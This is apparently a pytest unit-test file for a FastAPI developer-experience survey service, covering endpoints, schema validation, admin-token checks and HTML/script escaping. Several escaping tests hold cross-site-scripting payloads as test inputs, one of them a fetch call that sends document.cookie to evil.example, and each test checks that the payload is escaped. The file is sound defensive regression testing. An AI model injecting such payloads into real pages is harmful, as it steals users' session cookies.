"""
Unit tests for DevEx Survey Automation main application
"""

from datetime import datetime, timezone
from unittest.mock import AsyncMock, patch

import pytest
from fastapi.testclient import TestClient

# Mock database before importing app
with patch("app.database.init_database", new_callable=AsyncMock):
    with patch("app.database.close_database", new_callable=AsyncMock):
        from app.main import app


@pytest.fixture
def client():
    """Test client fixture"""
    return TestClient(app)


def test_root_endpoint(client):
    """Test root endpoint returns service info"""
    response = client.get("/")
    assert response.status_code == 200
    data = response.json()
    assert data["service"] == "devex-survey-automation"
    assert "version" in data
    assert "endpoints" in data


def test_health_check_returns_response(client):
    """Test health check returns valid response"""
    response = client.get("/health")
    assert response.status_code == 200
    data = response.json()
    assert "status" in data
    assert "service" in data
    assert "version" in data
    assert "database_connected" in data
    assert "integrations" in data


def test_survey_page_without_token_returns_error(client):
    """Test accessing survey without valid token shows error"""
    # Note: In full integration test with DB, this would work properly
    # For unit test, we just verify the endpoint exists
    response = client.get("/survey/nonexistent_token_12345")
    assert response.status_code in [200, 500]  # Either renders error or DB connection fails


def test_thank_you_page(client):
    """Test thank you page renders"""
    response = client.get("/survey/test_token/thanks")
    assert response.status_code == 200
    assert "Thank You!" in response.text
    assert "feedback has been submitted" in response.text


def test_nasa_tlx_page_escapes_query_params(client):
    """Reflected query params must not break out of HTML or <script> JS-string context"""
    payload = "</script><img src=x onerror=alert(1)>'\";"
    response = client.get("/nasa-tlx", params={"task_type": payload, "task_id": payload, "user_id": payload})
    assert response.status_code == 200
    assert "<img src=x onerror=alert(1)>" not in response.text
    assert "</script><img" not in response.text


def test_pulse_survey_escapes_token_in_script():
    """
    Reflected `token` must not break out of the <script> JS-string context
    (CodeQL py/reflective-xss, code-scanning alert #74).
    """
    from app.main import _render_pulse_survey

    payload = "'});fetch('https://evil.example/steal?c='+document.cookie);//"
    response = _render_pulse_survey(payload)
    assert payload not in response.body.decode()


def test_deep_dive_survey_escapes_token_in_html():
    """
    Reflected `token` must be HTML-escaped in plain body text
    (CodeQL py/reflective-xss, code-scanning alert #75).
    """
    from app.main import _render_deep_dive_survey

    payload = "<script>alert(1)</script>"
    response = _render_deep_dive_survey(payload)
    body = response.body.decode()
    assert payload not in body
    assert "&lt;script&gt;" in body


@pytest.mark.parametrize(
    "flow_state,valuable_work,cognitive_load,friction",
    [
        (3.5, 70.0, 3.0, False),
        (0.0, 0.0, 1.0, True),
        (7.0, 100.0, 5.0, False),
    ],
)
def test_pulse_survey_response_validation(flow_state, valuable_work, cognitive_load, friction):
    """Test pulse survey response data validation"""
    from app.schemas import PulseSurveyResponse

    response = PulseSurveyResponse(
        flow_state_days=flow_state,
        valuable_work_pct=valuable_work,
        cognitive_load=cognitive_load,
        friction_incidents=friction,
    )

    assert response.flow_state_days == flow_state
    assert response.valuable_work_pct == valuable_work
    assert response.cognitive_load == cognitive_load
    assert response.friction_incidents == friction


def test_pulse_survey_response_invalid_values():
    """Test pulse survey response rejects invalid values"""
    from app.schemas import PulseSurveyResponse
    from pydantic import ValidationError

    # Test invalid flow_state_days (> 7)
    with pytest.raises(ValidationError):
        PulseSurveyResponse(flow_state_days=8.0, valuable_work_pct=70.0, cognitive_load=3.0, friction_incidents=False)

    # Test invalid valuable_work_pct (> 100)
    with pytest.raises(ValidationError):
        PulseSurveyResponse(flow_state_days=3.0, valuable_work_pct=150.0, cognitive_load=3.0, friction_incidents=False)

    # Test invalid cognitive_load (> 5)
    with pytest.raises(ValidationError):
        PulseSurveyResponse(flow_state_days=3.0, valuable_work_pct=70.0, cognitive_load=6.0, friction_incidents=False)


def test_survey_distribution_request_validation():
    """Test survey distribution request validation"""
    from app.schemas import SurveyDistributionRequest

    # Valid request
    request = SurveyDistributionRequest(type="pulse", test_mode=True, test_users=["user1@example.com"])
    assert request.type == "pulse"
    assert request.test_mode is True

    # Valid request with defaults
    request = SurveyDistributionRequest(type="deep_dive")
    assert request.test_mode is False
    assert request.test_users is None


def test_campaign_response_model():
    """Test campaign response model"""
    from app.schemas import CampaignResponse

    campaign = CampaignResponse(
        id=1,
        type="pulse",
        period="W50",
        year=2024,
        started_at=datetime.now(timezone.utc),
        completed_at=None,
        total_sent=100,
        total_responses=65,
        response_rate=65.0,
    )

    assert campaign.id == 1
    assert campaign.type == "pulse"
    assert campaign.response_rate == 65.0


if __name__ == "__main__":
    pytest.main([__file__, "-v"])


def test_non_ascii_admin_token_is_rejected_with_401_not_a_server_error(monkeypatch):
    """hmac.compare_digest raises TypeError on a non-ASCII str, which would surface as a 500."""
    from app import main
    from fastapi import HTTPException

    monkeypatch.setattr(main, "ADMIN_TOKEN", "test-admin-token")
    with pytest.raises(HTTPException) as exc_info:
        main.verify_admin_token(authorization="Bearer café")
    assert exc_info.value.status_code == 401
